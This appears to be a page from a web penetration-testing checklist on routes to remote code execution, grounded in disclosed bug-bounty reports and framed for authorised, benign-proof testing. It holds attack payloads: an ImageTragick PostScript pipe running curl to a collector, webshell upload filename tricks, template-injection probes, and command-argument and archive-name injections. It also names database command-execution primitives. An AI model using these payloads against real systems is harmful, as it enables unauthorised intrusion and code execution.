<!-- status: done -->
## WEB-ACP-04 · RCE routes (disclosed-report grounded) {#web-acp-04}

> <span class="tag">`[AdvWebPentestChecklist]`</span> · **Teaches back to** [WEB-INJ-05 command injection](#web-inj-05) · [WEB-SRV-04 deserialization](#web-srv-04)

> ⚠ **Lab / authorised use only — can modify data, run code, bypass auth, or disrupt service.** Benign proof only; never run in production.

Every disclosed route to code execution on the server, by vector, each grounded in a real HackerOne report. RCE is the highest-impact finding — so the rule is strict: prove benignly and STOP. A harmless marker (sleep, arithmetic that echoes 49, a file written to /tmp, an out-of-band DNS/HTTP callback to your own collector) is full proof. Never run a reverse shell, read sensitive files, pivot, or run further OS commands. Get an explicit green light before the first execution attempt on any live target. Upload & media vectors

#### 🔴 **P1** ImageMagick / Ghostscript (ImageTragick) via image upload · H1 #422944 (Shopify Kit, 830 votes) · #403417 (Semrush, critical)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** uploaded images are processed by ImageMagick/GraphicsMagick with Ghostscript enabled and PS/EPS/PDF not disabled in policy.xml.

1. Craft a PostScript file saved with an image extension (e.g. poc.jpg).
2. Use the OutputFile (%pipe%...) primitive with a BENIGN command only — write a marker file or ping your collector.
3. Upload it where images are processed (avatar, logo, report image, bulk import).

~~~~text
PAYLOAD (benign): %!PS ... mark /OutputFile (%pipe%curl http://YOUR-COLLECTOR/$(id -un)) currentdevice putdeviceprops — marker only, no shell.
~~~~

**Confirm:** your collector receives the callback. Stop there.  
**Impact:** unauthenticated/authorized RCE on the image worker.

#### 🔴 **P1** Webshell via upload-filter bypass · H1 #506646 (Starbucks, 688 votes)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the filter can be tricked into storing an executable script in a web-reachable path.

1. Upload shell.asp/.aspx/.php/.jsp using a trailing space, double extension, or fake content-type.
2. Request the stored file; have it echo a unique benign marker only.
3. Injection vectors

~~~~text
PAYLOAD: shell.asp%20 · shell.php.jpg · body prints a fixed marker string
~~~~

**Confirm:** the file executes and returns your marker. Stop — no commands.  
**Impact:** unrestricted upload → RCE. (See the File-upload playbook.)

#### 🔴 **P1** SSTI → RCE · H1 #1104349 (Glovo, high)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** user input is interpolated into a server-side template (page, email, PDF, report name).

1. Send a template probe; if it evaluates, fingerprint the engine (Jinja2, Twig, Freemarker, Velocity, ERB, Handlebars).
2. Escalate to the engine's RCE gadget with a BENIGN marker (sleep / echo), not a shell.

~~~~text
PAYLOAD: {{7*7}} · ${7*7} · #{7*7} · <%= 7*7 %> → then engine-specific benign gadget
~~~~

**Confirm:** 49 renders, then a benign sleep/marker fires. Stop.  
**Impact:** SSTI → RCE.

#### 🔴 **P1** Argument / flag injection into a shelled-out command · H1 #658013 (GitLab git flag injection, $12,000)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** user input becomes an argument to a CLI the server runs (git, tar, ffmpeg, convert, curl, zip).

1. Inject an extra flag that causes a benign file write/read (e.g. git --output=, curl -o/--config).

~~~~text
PAYLOAD: ref=--output=/tmp/<marker> · --upload-file · --config=/dev/stdin
~~~~

**Confirm:** a benign file appears / a controlled read happens. Stop.  
**Impact:** flag injection → file overwrite → RCE.

#### 🔴 **P1** Command injection in import / unpack / processing · H1 #1609965 (GitLab import, $33,510)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an import/validator shells out on attacker-controlled names/paths.

1. Put a benign command substitution in an archive entry name / field consumed by the shell.

~~~~text
PAYLOAD: entry name x;echo <marker>|tee /tmp/<marker>;#
~~~~

**Confirm:** the benign marker file/callback appears. Stop.  
**Impact:** import → RCE. (See the Export/Import playbook.)

#### 🟠 **P2** Mail / sendmail command injection · H1 #59663 (Concrete CMS)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** a user-controlled address/field reaches a mail transport invoked via the shell.

1. Inject sendmail args / CRLF into the sender field during a mail-sending action (registration, notification).

**Confirm:** a benign marker (extra header / collector hit) proves injection. Stop.  
**Impact:** mail-layer command injection → RCE.

#### 🟠 **P2** SQLi → RCE (stacked queries / file write / COPY)
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an injectable query runs on a DB with code/file primitives.

1. Confirm injection benignly (time oracle), then note the DB-specific RCE path WITHOUT firing it on a live target: MSSQL xp_cmdshell, MySQL INTO OUTFILE webshell, PostgreSQL COPY ... TO PROGRAM.

**Confirm:** the injection + the primitive's availability — stop before executing.  
**Impact:** SQLi → OS RCE.

#### 🟠 **P2** XXE → file read / SSRF → RCE chain
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** an XML parser (upload, SAML, import, API) allows external entities.

1. Prove with a benign OOB entity; note escalation (expect://, internal service hit) only.
2. Deserialization & known-CVE vectors

**Confirm:** OOB callback received. Stop.  
**Impact:** XXE → read secrets / SSRF → RCE.

#### 🔴 **P1** Insecure deserialization → RCE
<span class="tag">`[AdvWebPentestChecklist]`</span>

> **When:** the app deserializes attacker-controlled data (cookies, tokens, hidden fields, caches, message queues).

1. Identify the format: Java (rO0/ac ed magic), PHP (O: serialized), Python pickle, Ruby/Marshal, .NET (AAEAAAD), Node node-serialize.
2. Build a gadget that only sleeps or calls your collector (e.g. ysoserial URLDNS/a sleep gadget) — never a shell.

**Confirm:** the timed delay or DNS/HTTP callback fires. Stop.  
**Impact:** deserialization → RCE.
